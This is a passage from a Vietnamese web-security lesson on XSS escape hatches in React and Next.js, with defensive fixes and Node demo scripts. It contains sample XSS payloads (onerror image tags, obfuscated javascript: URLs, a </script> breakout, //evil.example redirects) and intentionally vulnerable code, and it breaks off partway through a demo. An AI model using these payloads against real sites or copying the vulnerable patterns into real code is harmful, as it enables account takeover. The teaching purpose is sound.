<p>Tuy nhiên, quầy ngân hàng đó cũng lắp thêm <strong>năm cửa hông khẩn cấp</strong>: một khe nhận tờ rơi in sẵn (<code>dangerouslySetInnerHTML</code>), một đường dây nối ra liên kết ngoài (<code>href</code>), một chiếc móc cửa sau vươn thẳng qua quầy (<code>ref.current.innerHTML</code>), một khay đổ hàng loạt thẻ thông tin (<code>{...props}</code>), và một hộp kịch bản dữ liệu cho công cụ tìm kiếm (JSON-LD <code>&lt;script&gt;</code>). Nếu lập trình viên tự tay mở khoá một trong năm cửa hông này rồi đưa thẳng dữ liệu chưa kiểm của người dùng vào, tấm kính chống đạn ở chính giữa không thể cứu được.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-2-react-a1.webp" alt="Sơ đồ minh hoạ tấm kính chắn chuyển tia lửa đỏ thành khối xám vô hại ở giữa, trong khi năm cửa hông đang mở để tia lửa đỏ luồn vòng qua tấm chắn đi thẳng vào cửa sổ trình duyệt."></p>
<p><em>Hình trên:</em> chữ viết bình thường trong JSX đi qua tấm kính tự thoát ký tự của React và biến thành văn bản xám vô hại. Năm cửa thoát hiểm hay gặp — <code>dangerouslySetInnerHTML</code>, đường dẫn <code>href</code>/<code>router.push</code> không kiểm, tham chiếu DOM trực tiếp (<code>ref.current.innerHTML</code>), trải thuộc tính <code>{...props}</code> từ dữ liệu lạ và <code>JSON.stringify</code> trần trong thẻ <code>&lt;script&gt;</code> của Next.js — mở lối cho tia lửa đỏ vòng qua tấm kính đi thẳng vào trình duyệt nạn nhân.</p>

<p>Để hiểu <em>vì sao</em> JSX tự bảo vệ chữ thường (và ranh giới bảo vệ nằm ở đâu), hãy đi qua từng tầng từ lúc bạn viết JSX tới khi màn hình hiện ra:</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Biên dịch JSX</span><span class="lz-v">Trình biên dịch (SWC/Babel trong Next.js) đổi <code>&lt;div className="bio"&gt;{bio}&lt;/div&gt;</code> thành lời gọi hàm tạo đối tượng mô tả phần tử (<strong>React Element</strong>): <code>{ $$typeof: Symbol.for('react.element'), type: 'div', props: { className: 'bio', children: bio } }</code> (từ React 19 dùng <code>Symbol.for('react.transitional.element')</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">2. Kiểm dấu $$typeof</span><span class="lz-v">Trước khi dựng một đối tượng làm nút giao diện, React kiểm tra trường <code>$$typeof</code>. Vì <code>JSON.parse()</code> không bao giờ tạo ra được kiểu <code>Symbol</code> của JavaScript, kẻ xấu gửi một JSON giả mạo phần tử React qua API sẽ bị chặn ngay lập tức.</span></div>
  <div class="lz-layer"><span class="lz-k">3. CSR vs. SSR</span><span class="lz-v"><strong>Phía trình duyệt (CSR — Client-Side Rendering, dựng trên trình duyệt):</strong> React tạo nút văn bản DOM thuần (<code>document.createTextNode(bio)</code> / <code>textContent</code>) — tuyệt đối không dùng <code>innerHTML</code>. <strong>Phía máy chủ Next.js (SSR — Server-Side Rendering, dựng trên máy chủ):</strong> bộ dựng máy chủ mã hoá <code>&amp;</code>, <code>&lt;</code>, <code>&gt;</code>, <code>"</code>, <code>'</code> thành thực thể HTML (HTML entity) trước khi gửi xuống trình duyệt.</span></div>
  <div class="lz-layer"><span class="lz-k">4. Hiển thị an toàn</span><span class="lz-v">Nếu <code>bio</code> là <code>&lt;img src=x onerror=alert(1)&gt;</code>, người xem chỉ thấy đúng hàng chữ có dấu ngoặc nhọn in lên màn hình. Không thẻ <code>&lt;img&gt;</code> nào được tạo và không dòng JavaScript nào chạy.</span></div>
</div>

<p><strong>Giải thích nhanh cú pháp JS — <code>Symbol.for(...)</code> là gì?</strong> Trong JavaScript, <code>Symbol</code> là một kiểu dữ liệu nguyên thuỷ dùng làm "con dấu duy nhất" mà văn bản JSON không bao giờ làm giả được. Gọi <code>Symbol.for('react.element')</code> sẽ tra cứu (hoặc tạo một lần) con dấu dùng chung đó trong bảng đăng ký toàn cục:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Ví dụ minh hoạ cú pháp JS (3 dòng) — vì sao JSON không làm giả được Symbol</span>
const tag = Symbol.for('react.element');
const fromJson = JSON.parse('{"$$typeof":"react.element","type":"div"}');
console.log(fromJson.$$typeof === tag); <span class="tok-comment">// false — chuỗi không bao giờ bằng Symbol</span></code></pre>

<p>Đội ngũ React thêm trường <code>$$typeof</code> từ <strong>React 0.14</strong> chính để chặn một kiểu tấn công thật gọi là <strong>chèn phần tử React giả qua JSON (JSON-injected fake React elements)</strong>: nếu máy chủ hoặc cơ sở dữ liệu lỡ trả về một đối tượng JSON do kẻ xấu kiểm soát ở chỗ giao diện tưởng là chuỗi chữ, thì đối tượng giả <code>{ "$$typeof": ..., "type": "div", "props": { "dangerouslySetInnerHTML": { "__html": "..." } } }</code> cũng không thể vượt qua chốt kiểm <code>Symbol</code>. Bạn sẽ thấy chốt này chạy thật ở Demo 1.</p>

<table>
  <thead>
    <tr>
      <th>Mẫu code React / Next.js</th>
      <th>React tự bảo vệ?</th>
      <th>Vì sao / Chỗ nào vẫn thủng</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>&lt;p&gt;{userText}&lt;/p&gt;</code></td>
      <td><strong>Có</strong> (cả CSR &amp; SSR)</td>
      <td>Thành nút <code>Text</code> DOM ở trình duyệt và được mã hoá HTML entity ở máy chủ.</td>
    </tr>
    <tr>
      <td><code>&lt;input value={userText} /&gt;</code> hoặc <code>title={userText}</code></td>
      <td><strong>Có</strong> (cả CSR &amp; SSR)</td>
      <td>React thoát ký tự giá trị thuộc tính lúc SSR và gán property DOM an toàn lúc CSR.</td>
    </tr>
    <tr>
      <td><code>&lt;div dangerouslySetInnerHTML={{ __html: raw }} /&gt;</code></td>
      <td><strong>Không</strong></td>
      <td>Chính bạn ra lệnh cho React tắt chế độ tự escape và bơm thẳng chuỗi HTML thô.</td>
    </tr>
    <tr>
      <td><code>&lt;a href={userUrl}&gt;</code> / <code>&lt;Link href={userUrl}&gt;</code> / <code>router.push(url)</code></td>
      <td><strong>Chưa đủ</strong></td>
      <td>Thoát ký tự HTML không đụng gì tới <code>javascript:</code> hay <code>//evil.example</code>. React 16.9–18 chỉ cảnh báo ở dev; React 19 chặn <code>javascript:</code> (kể cả biến thể ngụy trang) ở <code>href</code>/<code>src</code> của JSX nhưng KHÔNG chặn <code>router.push</code>, <code>window.location</code>, <code>window.open</code>, <code>data:</code> hay chuyển hướng mở (<code>//</code>, <code>/&#92;</code>).</td>
    </tr>
    <tr>
      <td><code>ref.current.innerHTML = userText</code></td>
      <td><strong>Không</strong></td>
      <td>Gọi thẳng API DOM của trình duyệt trong <code>useEffect</code>, bỏ qua hoàn toàn React (DOM XSS).</td>
    </tr>
    <tr>
      <td><code>&lt;div {...apiProps} /&gt;</code></td>
      <td><strong>Không</strong></td>
      <td>Tên khoá JSON do kẻ xấu gửi có thể lén mang theo <code>dangerouslySetInnerHTML</code>, <code>href</code> hoặc sự kiện chuột.</td>
    </tr>
    <tr>
      <td><code>&lt;script type="application/ld+json" dangerouslySetInnerHTML={{ __html: JSON.stringify(obj) }} /&gt;</code></td>
      <td><strong>Không</strong></td>
      <td><code>JSON.stringify</code> giữ nguyên <code>&lt;/script&gt;</code>, khiến trình duyệt đóng sớm thẻ script ngay lúc SSR.</td>
    </tr>
  </tbody>
</table>

<h3>Cửa thoát hiểm 1: <code>dangerouslySetInnerHTML</code> — và vì sao phần lớn tính năng không hề cần nó</h3>
<p>Tác giả React cố tình đặt tên <code>dangerouslySetInnerHTML={{ __html: ... }}</code> dài ngoằng và nghe đáng sợ vì hai lý do: thứ nhất, buộc bạn khựng lại suy nghĩ trước khi gõ; thứ hai, giúp người duyệt code (reviewer) và công cụ quét tự động tìm ra mọi chỗ dùng nó trong cả dự án chỉ bằng một lệnh tìm kiếm. Việc ép truyền vào một object <code>{ __html: string }</code> thay vì chuỗi thường cũng tránh việc ai đó lỡ tay truyền nhầm biến văn bản bình thường.</p>
<p>Trong đồ án sinh viên (như SWP391 hay web khoá học Next.js), lập trình viên hay với tới <code>dangerouslySetInnerHTML</code> ở hai tình huống:</p>
<ul>
  <li><strong>Tình huống A — Thực ra KHÔNG hề cần HTML thô:</strong> tô sáng từ khoá tìm kiếm (<code>text.replace(q, '&lt;mark&gt;...&lt;/mark&gt;')</code>), biến ký tự xuống dòng <code>&#92;n</code> thành <code>&lt;br&gt;</code>, hay in đậm tên người dùng trong câu thông báo. Mọi trường hợp này đều viết được bằng <strong>mảng nút JSX an toàn</strong> mà không đụng một dòng HTML thô nào!</li>
  <li><strong>Tình huống B — Thực sự cần nội dung định dạng giàu (rich HTML / Markdown):</strong> trình soạn bài blog (TipTap/Quill), nội dung bài học, hay bình luận Markdown. Lúc đó bạn <em>bắt buộc</em> phải cho HTML đi qua bộ lọc sạch theo danh sách trắng (<strong>HTML sanitizer</strong>) như <strong>DOMPurify</strong> hoặc <strong><code>sanitize-html</code></strong> — ta sẽ học chuyên sâu ở <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>.</li>
</ul>

<p><strong>Nếu một nhóm dùng Next.js chỉ làm sạch HTML bên trong <code>useEffect</code> ở phía trình duyệt thì sao?</strong> Hãy nhìn thứ tự chạy của <strong>SSR (Server-Side Rendering)</strong> và <strong>Hydration (quá trình React ở client khớp cây DOM với HTML đã dựng từ server và gắn sự kiện)</strong>: Next.js dựng trang trên máy chủ <em>trước</em> rồi gửi HTML thô qua HTTP xuống trình duyệt. Nếu bạn chỉ gọi bộ lọc sạch trong <code>useEffect</code>, thì thẻ độc <code>&lt;img src=x onerror="..."&gt;</code> đã có mặt ngay trong phản hồi SSR đầu tiên và <strong>chạy luôn trên trình duyệt nạn nhân trước khi <code>useEffect</code> kịp khởi động</strong>! Khi dùng <code>dangerouslySetInnerHTML</code> trong Next.js, bước làm sạch phải chạy <strong>trước khi dựng trên máy chủ</strong> (hoặc ở backend trước khi lưu/trả API), không bao giờ để "gắn xong lên DOM rồi mới dọn". Lưu ý thực tế trên Node.js: bản <code>dompurify</code> thường cần DOM trình duyệt (<code>window</code>/<code>document</code>) nên không chạy trần trên server Node — để làm sạch trước SSR hãy dùng <code>isomorphic-dompurify</code> (bọc DOMPurify kèm <code>jsdom</code> trên Node) hoặc thư viện thuần Node như <code>sanitize-html</code> (ta sẽ cấu hình chi tiết ở <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>).</p>

<pre><code class="language-javascript"><span class="tok-comment">// Đoạn TSX React/Next.js minh hoạ (không chạy trực tiếp trong bài; cùng hành vi với Demo 1 &amp; 2 dưới)</span>
<span class="tok-comment">// CÓ LỖ HỔNG: tự nối chuỗi HTML chỉ để tô sáng từ khoá tìm kiếm</span>
export function UnsafeSearchSnippet({ text, query }) {
  const html = text.replaceAll(query, &#96;&lt;mark&gt;&#36;{query}&lt;/mark&gt;&#96;);
  return &lt;p dangerouslySetInnerHTML={{ __html: html }} /&gt;;
}

<span class="tok-comment">// AN TOÀN: tách thành mảng chữ thường + thẻ JSX &lt;mark&gt; — React tự escape toàn bộ</span>
export function SafeSearchSnippet({ text, query }) {
  if (!query) return &lt;p&gt;{text}&lt;/p&gt;;
  const parts = text.split(query);
  return (
    &lt;p&gt;
      {parts.map((part, i) =&gt; (
        &lt;span key={i}&gt;
          {part}
          {i &lt; parts.length - 1 &amp;&amp; &lt;mark&gt;{query}&lt;/mark&gt;}
        &lt;/span&gt;
      ))}
    &lt;/p&gt;
  );
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Tin rằng <code>dangerouslySetInnerHTML</code> an toàn vì HTML lấy từ cơ sở dữ liệu PostgreSQL của chính mình.</strong> Hãy nhớ Stored XSS ở <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>: Prisma và truy vấn SQL tham số hoá chỉ chặn SQL injection, chứ <em>không</em> chặn việc lưu chuỗi <code>&lt;img src=x onerror="..."&gt;</code> vào cột <code>TEXT</code>. Hễ người dùng khác, tệp CSV nhập vào, hay webhook bên ngoài có thể ghi dữ liệu vào cột đó, đổ thẳng nó ra <code>dangerouslySetInnerHTML</code> mà không làm sạch là dính ngay Stored XSS.</p></div>

<h3>Cửa thoát hiểm 2: <code>href="javascript:"</code>, mẹo qua mặt giao thức và điều hướng Next.js</h3>
<p>Giả sử trang hồ sơ sinh viên cho phép gắn đường link portfolio cá nhân: <code>&lt;a href={user.website}&gt;Portfolio&lt;/a&gt;</code>. Không hề có <code>dangerouslySetInnerHTML</code> nào — hoàn toàn là JSX bình thường! Kẻ xấu điền vào ô website dòng <code>javascript:fetch('/api/admin/promote',{method:'POST',credentials:'include'})</code>. Nhìn kỹ điều xảy ra khi React thoát ký tự HTML cho chuỗi đó: <strong>không hề có dấu <code>&lt;</code> hay <code>&gt;</code> nào</strong> để thoát, nên chuỗi <code>javascript:...</code> nằm nguyên vẹn trong thuộc tính <code>href</code>. Khoảnh khắc giảng viên, nhà tuyển dụng hay admin bấm vào nút "Portfolio", trình duyệt coi giao thức giả (<strong>pseudo-protocol</strong>) <code>javascript:</code> là mã lệnh và chạy ngay trong origin của trang bạn.</p>

<p><strong>React tự bảo vệ chỗ này tới đâu qua các phiên bản?</strong> Hãy nắm thật chính xác — câu này phỏng vấn hay hỏi:</p>
<ul>
  <li><strong>React 16.9 đến React 18 (bao gồm các app Next.js 14):</strong> React chỉ in một dòng cảnh báo đỏ trong console ở môi trường <em>development</em> (<em>"A future version of React will block javascript: URLs as a security precaution"</em>), còn khi build production thì <strong>vẫn xuất nguyên <code>href="javascript:..."</code> ra DOM</strong>.</li>
  <li><strong>React 19 (và Next.js 15+ dùng React 19):</strong> bộ lọc URL tích hợp của React đã chặn <code>javascript:</code> — kể cả các biến thể ngụy trang như chữ hoa-thường lẫn lộn (<code>JaVaScRiPt:</code>), khoảng trắng hoặc ký tự điều khiển C0 ở đầu chuỗi, và tab/xuống dòng chen giữa (<code>java&#92;tscript:</code>) — ở thuộc tính <code>href</code>/<code>src</code> (cùng <code>action</code>/<code>formAction</code>) của JSX, thay bằng đoạn ném lỗi (<code>javascript:throw new Error('React has blocked a javascript: URL as a security precaution.')</code>).</li>
  <li><strong>Vì sao bạn VẪN PHẢI dùng allowlist ngay cả khi chạy React 19:</strong> (1) các hàm điều hướng bằng code như <code>router.push(returnUrl)</code> của Next.js, <code>window.location.href = returnUrl</code> hay <code>window.open(url)</code> <em>không</em> đi qua bộ lọc thuộc tính JSX của React; (2) các giao thức nguy hiểm khác như <code>data:text/html,...</code> không bị chặn bởi riêng chốt kiểm <code>javascript:</code>; (3) đường dẫn tương đối theo giao thức (<strong>protocol-relative URL</strong>) như <code>//evil.example/login</code> hoặc biến thể gạch chéo ngược <code>/&#92;evil.example/login</code> gây lỗ hổng <strong>Open Redirect (chuyển hướng mở)</strong> lừa đảo đăng nhập trong luồng <code>?returnUrl=...</code>; và (4) rất nhiều hệ thống thực tế vẫn đang chạy React 18 trở xuống!</li>
</ul>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Lọc danh sách đen ngây thơ</span><span class="lz-d">Dev viết <code>if (url.startsWith('javascript:')) return '#'</code>. Kẻ xấu gửi <code>"  JaVaScRiPt:alert(1)"</code> hoặc <code>"java&#92;tscript:alert(1)"</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Lọt qua JSX escape</span><span class="lz-d">Cả hai chuỗi đều không bắt đầu bằng chữ thường <code>javascript:</code> và không chứa <code>&lt;</code> hay <code>&gt;</code>, nên trên React 18 (hoặc qua lệnh điều hướng JS) nó lọt thẳng qua.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Trình duyệt chuẩn hoá URL</span><span class="lz-d">Theo chuẩn WHATWG URL, trình duyệt cắt bỏ ký tự điều khiển C0 (<code>U+0000</code>–<code>U+001F</code>) và dấu cách (<code>U+0020</code>) ở <em>cả hai đầu</em>, đồng thời xoá sạch tab (<code>U+0009</code>), LF (<code>U+000A</code>) và CR (<code>U+000D</code>) ở <em>mọi vị trí</em> trong URL trước khi đọc tên giao thức — đó là lý do <code>safeReactHref</code> phải chặn <code>[&#92;u0000-&#92;u001f&#92;u007f]</code> ngay từ đầu.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Mã độc chạy khi bấm</span><span class="lz-d">Trên React 18 hoặc qua hàm chuyển hướng bằng JS, người dùng bấm link là mã độc chạy ngay trong origin của bạn (hoặc bị đẩy sang trang lừa đảo).</span></div>
</div>

<p>Cách vá triệt để duy nhất là hàm <strong>danh sách trắng giao thức (protocol allowlist)</strong> như <code>safeReactHref</code> ở Demo 2: trước hết chặn mọi chuỗi chứa ký tự điều khiển ASCII (<code>[&#92;u0000-&#92;u001f&#92;u007f]</code> — dập ngay trò giấu tab/xuống dòng/null byte), cắt khoảng trắng hai đầu, chỉ cho phép đường dẫn nội bộ bắt đầu bằng đúng một dấu gạch chéo đơn qua <code>/^&#92;/(?![&#92;/&#92;&#92;])/</code> (chặn cả <code>//evil.example</code> lẫn <code>/&#92;evil.example</code>), còn lại dùng <code>new URL(cleaned)</code> có sẵn của JavaScript để kiểm tra <code>parsed.protocol</code> bắt buộc nằm trong <code>Set(['http:', 'https:', 'mailto:'])</code>. Mọi thứ khác trả về <code>'#'</code>. Đừng quên gắn thêm <code>rel="noopener noreferrer"</code> cho link ngoài mở tab mới (<code>target="_blank"</code>).</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Tự viết <code>!url.startsWith('javascript:')</code> hoặc nghĩ React 19 đã lo hết mọi link.</strong> Danh sách đen bỏ sót chữ hoa thường lẫn lộn (<code>JaVaScRiPt:</code>), khoảng trắng đầu chuỗi, ký tự tab ẩn (<code>java&#92;tscript:</code>), <code>data:</code>, <code>//evil.example</code> và <code>/&#92;evil.example</code>. Ngay cả trên React 19, lấy thẳng <code>searchParams.get('next')</code> đưa vào <code>router.push(next)</code> hoặc <code>redirect(next)</code> của Next.js vẫn hở Open Redirect hoặc điều hướng độc hại. Hãy dùng chung đúng một hàm allowlist ở mọi nơi.</p></div>

<h3>Cửa thoát hiểm 3: DOM ref trực tiếp, trải prop <code>{...props}</code> và vỡ thẻ JSON-LD khi SSR trong Next.js</h3>
<p>Khi đội ngũ đã thuộc bài tránh <code>dangerouslySetInnerHTML</code> và <code>href</code>, vẫn còn ba cửa thoát hiểm tinh vi hơn rất hay lọt qua khâu review code React và Next.js thật:</p>

<ol>
  <li><strong>Tham chiếu DOM trực tiếp (<code>useRef</code> + <code>ref.current.innerHTML</code>):</strong> Khi bọc một thư viện biểu đồ, bản đồ hay tooltip bên thứ ba trong <code>useEffect</code>, bạn thường lấy thẻ DOM thật bằng <code>useRef&lt;HTMLDivElement&gt;(null)</code> (cặp ngoặc nhọn <code>&lt;HTMLDivElement&gt;</code> là <em>generic</em> của TypeScript báo cho trình biên dịch biết <code>ref.current</code> trỏ tới một thẻ <code>&lt;div&gt;</code> hoặc <code>null</code>). Gán <code>ref.current.innerHTML = queryNote</code> là bước thẳng ra ngoài vòng bảo vệ của React và tạo ra đúng lỗi DOM-based XSS của Bài 2.1. Hãy đổi sang <code>ref.current.textContent</code> hoặc dựng nội dung bằng state/JSX của React.</li>
  <li><strong>Trải thuộc tính không tin cậy (<strong>Prop spreading</strong> — <code>&lt;div {...apiProps} /&gt;</code>):</strong> Trong JavaScript/JSX, cú pháp trải đối tượng <code>{...obj}</code> sao chép toàn bộ cặp khoá–giá trị của <code>obj</code> thành thuộc tính của thẻ — ví dụ <code>const p = { id: 'a', title: 'hi' }; &lt;div {...p} /&gt;</code> tương đương <code>&lt;div id="a" title="hi" /&gt;</code>. Nếu <code>apiProps</code> lấy từ JSON API, cột JSONB trong PostgreSQL hay tham số URL mà kẻ xấu sửa được tên khoá, kẻ xấu chỉ việc gửi thêm khoá <code>"dangerouslySetInnerHTML": { "__html": "&lt;svg onload=...&gt;" }</code> (hoặc <code>"href": "javascript:..."</code>). React sẽ ngoan ngoãn thực thi prop đó! Luôn chọn tường minh từng prop cho phép (<code>const { title, roomCode } = apiProps</code>).</li>
  <li><strong>Vỡ thẻ <code>&lt;script&gt;</code> JSON-LD khi SSR trong Next.js (<code>&lt;/script&gt;</code> breakout):</strong> Các trang Next.js rất hay nhúng dữ liệu cấu trúc SEO (Schema.org JSON-LD) bằng <code>&lt;script type="application/ld+json" dangerouslySetInnerHTML={{ __html: JSON.stringify(product) }} /&gt;</code>. Dù luồng hydration nội bộ của <em>chính</em> Next.js đã tự thoát dấu <code>&lt;</code>, hàm <strong><code>JSON.stringify()</code> của JavaScript KHÔNG hề thoát <code>&lt;</code> hay <code>&gt;</code></strong>. Nếu tên sản phẩm hay tên khoá học do người dùng nhập có chứa <code>&lt;/script&gt;&lt;script&gt;fetch('/api/admin')&lt;/script&gt;</code>, trình phân tích HTML của trình duyệt sẽ đóng ngay thẻ script JSON-LD ở giữa chừng rồi chạy thẻ <code>&lt;script&gt;</code> mới của kẻ xấu! Cách vá: thay <code>&lt;</code> → <code>&#92;u003c</code> (kèm <code>&gt;</code> → <code>&#92;u003e</code> và <code>&amp;</code> → <code>&#92;u0026</code>) — đây mới chính là bước chặn đứng lỗi vỡ thẻ <code>&lt;/script&gt;</code>; việc thoát thêm hai ký tự tách dòng Unicode <code>U+2028</code> và <code>U+2029</code> là lớp phòng thủ bổ sung cho các trình phân tích JS cũ trước ES2019 (nơi hai ký tự này nằm trần trong chuỗi có thể gây lỗi cú pháp).</li>
</ol>

<p><strong>Còn React Server Components (RSC — Thành phần chạy phía máy chủ) trong Next.js App Router thì sao?</strong> Người mới hay hỏi liệu RSC có khác gì về XSS không. Câu trả lời rất gọn: RSC dựng JSX trên máy chủ và <strong>vẫn tự escape chữ thường trong JSX</strong> hệt như Client Component — đồng thời các cửa thoát hiểm (<code>dangerouslySetInnerHTML</code>, <code>href</code> chưa kiểm, <code>{...untrustedProps}</code>, <code>JSON.stringify</code> trần trong JSON-LD, cộng thêm <code>ref.current.innerHTML</code> ở phía client) vẫn nguy hiểm y hệt nhau.</p>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-2-2-react-a2.webp" alt="So sánh hai luồng dựng trang từ máy chủ tới trình duyệt: luồng trên không an toàn khiến payload phá vỡ khung JSON và chạm thẳng DOM, còn luồng dưới đi qua chốt lọc giao thức, chọn prop tường minh và mã hoá JSON an toàn."></p>
<p><em>Hình trên:</em> luồng SSR xuống trình duyệt thiếu bảo vệ (trên) khi <code>JSON.stringify</code> trần phá vỡ khung <code>&lt;script&gt;</code> và DOM ref chạm thẳng cây DOM, đối chiếu với luồng đã vá (dưới) đi qua chốt lọc giao thức URL, chọn prop tường minh và mã hoá JSON-LD an toàn.</p>

<h4>Các điểm nhận nguy hiểm (sink) khác hay gặp ngoài JSX cơ bản</h4>
<p>Khi phỏng vấn hoặc duyệt code thực tế, người kiểm tra còn soi thêm những sink frontend rất phổ biến nằm ngoài năm cửa thoát hiểm kinh điển trên:</p>
<table>
  <thead>
    <tr>
      <th>Sink / Mẫu code</th>
      <th>Vì sao nguy hiểm</th>
      <th>Cách làm an toàn</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>&lt;iframe srcDoc={html} /&gt;</code> hoặc <code>&lt;iframe src={url} /&gt;</code></td>
      <td><code>srcDoc</code> dựng thẳng HTML thô (cùng origin với trang mẹ trừ khi khoá <code>sandbox</code> không có <code>allow-same-origin</code>); <code>src</code> không kiểm có thể nạp tài liệu <code>javascript:</code> hoặc <code>data:</code>.</td>
      <td>Tránh đưa HTML chưa tin cậy vào <code>srcDoc</code>; lọc <code>src</code> bằng allowlist và gắn <code>sandbox</code> chặt (hoặc đặt nội dung người dùng sang một tên miền sandbox riêng).</td>
    </tr>
    <tr>
      <td><code>eval(str)</code>, <code>new Function(str)</code>, <code>setTimeout(str, ms)</code> / <code>setInterval(str, ms)</code></td>
      <td>Truyền chuỗi chịu ảnh hưởng từ người dùng vào bất kỳ hàm thực thi mã JS nào sẽ chạy mã tuỳ ý hoàn toàn ngoài lớp JSX của React.</td>
      <td>Tuyệt đối không truyền chuỗi vào timer hay <code>eval</code>; luôn truyền hàm callback (<code>setTimeout(() =&gt; fn(), 500)</code>) và đọc dữ liệu bằng <code>JSON.parse()</code>.</td>
    </tr>
    <tr>
      <td>Thư viện Markdown (<code>react-markdown</code>, <code>marked</code>)</td>
      <td><code>react-markdown</code> an toàn mặc định (dựng cây phần tử React thay vì HTML thô), <strong>trừ khi</strong> bạn bật <code>rehype-raw</code> mà không đi kèm <code>rehype-sanitize</code> — lúc đó XSS qua HTML thô mở lại ngay! Tương tự, <code>marked.parse()</code> trả về chuỗi HTML thô.</td>
      <td>Giữ <code>react-markdown</code> ở chế độ không chạy HTML thô, hoặc ghép <code>rehype-raw</code> kèm <code>rehype-sanitize</code>; làm sạch đầu ra của <code>marked</code> trước khi render (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>).</td>
    </tr>
    <tr>
      <td><code>&lt;a href={url} target="_blank"&gt;</code> thiếu <code>rel="noopener"</code></td>
      <td>Không phải XSS trực tiếp, nhưng ở trình duyệt cũ hoặc một số trường hợp đặc biệt, tab mới mở có thể truy cập <code>window.opener</code> để điều hướng ngược tab gốc sang trang lừa đảo (reverse tabnabbing) và dùng chung tiến trình; thiếu <code>noreferrer</code> còn làm lộ header <code>Referer</code>.</td>
      <td>Luôn gắn <code>rel="noopener noreferrer"</code> cho mọi liên kết ngoài mở tab mới (<code>target="_blank"</code>) bên cạnh việc lọc <code>href</code> bằng <code>safeReactHref()</code>.</td>
    </tr>
    <tr>
      <td>Các DOM sink trực tiếp khác (<code>insertAdjacentHTML</code>, <code>outerHTML</code>, <code>document.write</code>)</td>
      <td>Giống hệt <code>ref.current.innerHTML</code>: bỏ qua React và bơm thẳng chuỗi vào trình phân tích HTML của trình duyệt.</td>
      <td>Dùng <code>textContent</code>, state/JSX của React hoặc API tạo nút DOM an toàn (<code>document.createElement</code> + <code>textContent</code>).</td>
    </tr>
  </tbody>
</table>

<h3>Chạy thử từng bước trên máy bạn: khai thác → vá → quét tĩnh → viết test</h3>
<p>Hãy chạy bốn script Node.js thuần (Node 22+, chạy được trên macOS/Windows/Linux — không cần <code>npm install</code>, không gọi mạng ngoài). Vì Node.js thuần không cài sẵn thư viện React, Demo 1 và Demo 2 dùng bản mô phỏng gọn ~35 dòng (<code>el</code> và <code>renderToHtml</code>) thay cho <code>React.createElement</code> và <code>ReactDOMServer.renderToString</code>, cộng thêm một hàm giả DOM nhỏ (<code>createMockDomNode</code>) để so sánh <code>ref.current.innerHTML</code> với <code>ref.current.textContent</code>. Lưu ý điểm đơn giản hoá so với React thật: trong React thật, <code>children</code> nằm bên trong <code>props.children</code> (chứ không tách thành trường riêng) và còn có cơ chế đối chiếu Fiber — nhưng mọi kết luận về thoát ký tự, <code>$$typeof</code> và các lỗ hổng cửa thoát hiểm dưới đây đều đúng hệt như trên React/Next.js thật.</p>

<h4>Demo 1: Nhìn React tự escape — rồi tự tay mở cả năm cửa thoát hiểm</h4>
<p>Chạy lệnh <code>node chay/sec-2-2-react/01-react-escape-va-cua-thoat.mjs</code>. Quan sát <code>[A]</code> và <code>[G]</code> tự an toàn, trong khi cả năm cửa thoát hiểm — <code>[B]</code>, <code>[C]</code>, <code>[D]</code>, <code>[E]</code> và <code>[F]</code> — đều để lọt mã độc hoặc bị qua mặt:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Tệp : chay/sec-2-2-react/01-react-escape-va-cua-thoat.mjs</span>
<span class="tok-comment">// Chạy: node chay/sec-2-2-react/01-react-escape-va-cua-thoat.mjs</span>

const REACT_ELEMENT_TYPE = Symbol.for('react.element');

function escapeHtml(value) {
  return String(value)
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#x27;');
}

<span class="tok-comment">// Bản mô phỏng React.createElement (React thật đặt children trong props.children)</span>
function el(type, props, ...children) {
  return { $$typeof: REACT_ELEMENT_TYPE, type, props: props ?? {}, children: children.flat() };
}

<span class="tok-comment">// Bản mô phỏng ReactDOMServer.renderToString (tự escape chữ + các cửa thoát hiểm thực tế)</span>
function renderToHtml(node) {
  if (node == null || typeof node === 'boolean') return '';
  if (typeof node === 'string' || typeof node === 'number') return escapeHtml(node);
  if (Array.isArray(node)) return node.map(renderToHtml).join('');
  if (typeof node === 'object') {
    if (node.$$typeof !== REACT_ELEMENT_TYPE) {
      throw new Error('Blocked invalid React element (missing $$typeof Symbol)');
    }
    const { type, props, children } = node;
    let attrs = '';
    for (const [k, v] of Object.entries(props)) {
      if (k === 'dangerouslySetInnerHTML' || v == null || typeof v === 'function') continue;
      attrs += &#96; &#36;{k}="&#36;{escapeHtml(v)}"&#96;;
    }
    if (props.dangerouslySetInnerHTML &amp;&amp; typeof props.dangerouslySetInnerHTML.__html === 'string') {
      <span class="tok-comment">// Cửa thoát hiểm: bỏ qua tự escape và chèn thẳng chuỗi HTML</span>
      return &#96;&lt;&#36;{type}&#36;{attrs}&gt;&#36;{props.dangerouslySetInnerHTML.__html}&lt;/&#36;{type}&gt;&#96;;
    }
    return &#96;&lt;&#36;{type}&#36;{attrs}&gt;&#36;{children.map(renderToHtml).join('')}&lt;/&#36;{type}&gt;&#96;;
  }
  return '';
}

<span class="tok-comment">// Hàm giả DOM nhỏ để so sánh ref.current.innerHTML với ref.current.textContent</span>
function createMockDomNode(tag = 'div') {
  let rawHtml = '';
  return {
